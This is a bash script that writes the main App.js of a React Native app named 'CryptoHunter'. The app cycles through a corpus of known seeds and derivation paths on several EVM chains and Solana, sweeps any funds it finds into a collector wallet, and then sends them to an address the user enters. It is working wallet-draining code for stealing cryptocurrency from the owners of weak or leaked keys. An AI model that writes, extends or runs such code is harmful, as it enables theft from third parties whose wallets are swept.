#!/usr/bin/env bash
set -euo pipefail

cat > App.js <<'X'
import React, { useState, useRef, useCallback, useEffect } from 'react';
import {
  SafeAreaView, View, Text, TextInput, TouchableOpacity, ScrollView,
  StyleSheet, ActivityIndicator, AppState, Alert, NativeModules, PermissionsAndroid,
} from 'react-native';
import { CHAINS, ORDER, corpus, dEvm, dSol, sweep, base58 } from './src/core';

const N = NativeModules.Notifier;
const ACC = { SOL:'#14f195', BASE:'#0052ff', POL:'#8247e5', ARB:'#28a0f0', BNB:'#f3ba2f' };
const C = { bg:'#050505', p:'#0c0c0e', bd:'#1c1c20', tx:'#e6e6e8', dim:'#5f5f68',
  blue:'#3d8bff', red:'#ff3b47', green:'#22d36b', bright:'#5cff9d' };
let ID = 0;

const rnd32 = () => Array.from(crypto.getRandomValues(new Uint8Array(32)))
  .map((x) => x.toString(16).padStart(2, '0')).join('');

export default function App() {
  const [dest, setDest] = useState('');
  const [logs, setLogs] = useState([]);
  const [run, setRun] = useState(false);
  const [active, setActive] = useState(null);
  const [pile, setPile] = useState({ usd: 0, n: 0 });
  const [pkey, setPkey] = useState({ e: '', s: '' });
  const stop = useRef(false);
  const pileRef = useRef(null);
  const pileTot = useRef({ usd: 0, n: 0 });
  const runRef = useRef(false);
  const notified = useRef(false);
  const ref = useRef(null);

  const push = useCallback((k, m) => {
    const ts = new Date().toTimeString().slice(0, 8);
    setLogs((l) => [...l.slice(-500), { id: ++ID, ts, k, m }]);
  }, []);
  const log = { info:(m)=>push('i',m), blue:(m)=>push('i',m), red:(m)=>push('r',m),
    green:(m)=>push('g',m), bright:(m)=>push('b',m) };

  const initPile = () => {
    if (pileRef.current) return;
    const a = rnd32();
    const b = rnd32();
    const evm = dEvm(a, "m/44'/60'/0'/0/0");
    const sol = dSol(b, "m/44'/501'/0'/0'");
    pileRef.current = {
      evm: { s: a, address: evm.address, pk: evm.pk },
      sol: { s: b, address: sol.address, seed: sol.seed },
    };
    global.__PILE__ = pileRef.current;
    setPkey({ e: evm.pk, s: base58.encode(sol.seed) });
  };

  const purge = useCallback(() => {
    stop.current = true; runRef.current = false;
    pileRef.current = null; global.__PILE__ = null;
    pileTot.current = { usd: 0, n: 0 };
    setRun(false); setPile({ usd: 0, n: 0 }); setPkey({ e: '', s: '' });
    notified.current = false;
    push('b', 'MEMORIA PURGADA · claves borradas');
  }, [push]);

  useEffect(() => {
    const s = AppState.addEventListener('change', (st) => {
      if (st !== 'background') return;
      if (runRef.current) return;
      const t = pileTot.current;
      if (t.usd > 0 || t.n > 0) {
        push('b', 'PILA CON FONDOS · claves conservadas');
        return;
      }
      purge();
    });
    return () => s.remove();
  }, [purge, push]);

  const scan = async (key) => {
    const c = CHAINS[key];
    const t = dest.trim();
    if (c.kind === 'evm' && !/^0x[0-9a-fA-F]{40}$/.test(t))
      return Alert.alert('Destino inválido', 'Pegá una dirección 0x… válida.');
    if (c.kind === 'sol' && !/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(t))
      return Alert.alert('Destino inválido', 'Solana necesita base58, no 0x.');

    initPile();
    try {
      if (NativeModules.Notifier && Number(require('react-native').Platform.Version) >= 33) {
        await PermissionsAndroid.request(PermissionsAndroid.PERMISSIONS.POST_NOTIFICATIONS);
      }
    } catch (_) {}

    stop.current = false; runRef.current = true; notified.current = false;
    setRun(true); setActive(key); setLogs([]);
    log.blue(`═══ CRYPTOHUNTER · ${c.label} ═══`);
    log.blue(`destino: ${t}`);

    const list = corpus(c.kind);
    log.blue(`CORPUS CARGADO · ${list.length} rutas conocidas`);
    let n = 0;

    for (const e of list) {
      if (stop.current) break;
      const src = c.kind === 'evm' ? dEvm(e.s, e.p) : dSol(e.s, e.p);
      log.blue(`→ ${src.address} · ${e.p}`);
      try {
        const r = await sweep(c, src, null, log);
        if (r) {
          pileTot.current = { usd: pileTot.current.usd + r.usd, n: pileTot.current.n + 1 };
          setPile({ ...pileTot.current });
          log.green(`ACREDITADO EN PILA · ${r.amount} ${c.sym}`);
          if (pileTot.current.usd >= 5 && !notified.current) {
            notified.current = true;
            try { N?.show('CryptoHunter', `Pila rentable: $${pileTot.current.usd.toFixed(2)}. Pulsá ENVIAR.`); } catch (_) {}
            log.bright('⚠ PILA RENTABLE · pulsá ENVIAR');
          }
        }
      } catch (err) { log.red(String(err.message).slice(0, 56)); }
      n++;
    }
    log.blue(`${stop.current ? 'HILO CANCELADO' : 'CICLO COMPLETO'} · ${n} auditadas`);
    runRef.current = false; setRun(false);
    try { N?.show('CryptoHunter', 'Ciclo finalizado.'); } catch (_) {}
  };

  const halt = () => {
    stop.current = true; runRef.current = false; setRun(false);
    log.red('STOP · hilos cancelados');
  };

  const send = async () => {
    if (!pileRef.current) return Alert.alert('Pila vacía', 'Escaneá una red primero.');
    const t = dest.trim();
    if (!t) return Alert.alert('Falta destino', 'Pegá tu dirección de retiro.');
    stop.current = true; runRef.current = true; setRun(true);
    log.blue('═══ LIQUIDANDO PILA → DESTINO ═══');
    for (const k of ORDER) {
      const c = CHAINS[k];
      const ok = c.kind === 'evm' ? /^0x[0-9a-fA-F]{40}$/.test(t) : /^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(t);
      if (!ok) continue;
      const src = c.kind === 'evm'
        ? dEvm(pileRef.current.evm.s, "m/44'/60'/0'/0/0")
        : dSol(pileRef.current.sol.s, "m/44'/501'/0'/0'");
      try {
        const r = await sweep(c, src, t, log);
        if (r) log.bright(`RETIRADO ${r.amount} ${c.sym}`);
      } catch (e) { log.red(`${c.sym}: ${String(e.message).slice(0, 50)}`); }
    }
    runRef.current = false; setRun(false);
    try { N?.show('CryptoHunter', 'Liquidación terminada.'); } catch (_) {}
    log.blue('═══ FIN ═══');
  };
X

echo "  ok: 03-app-a"
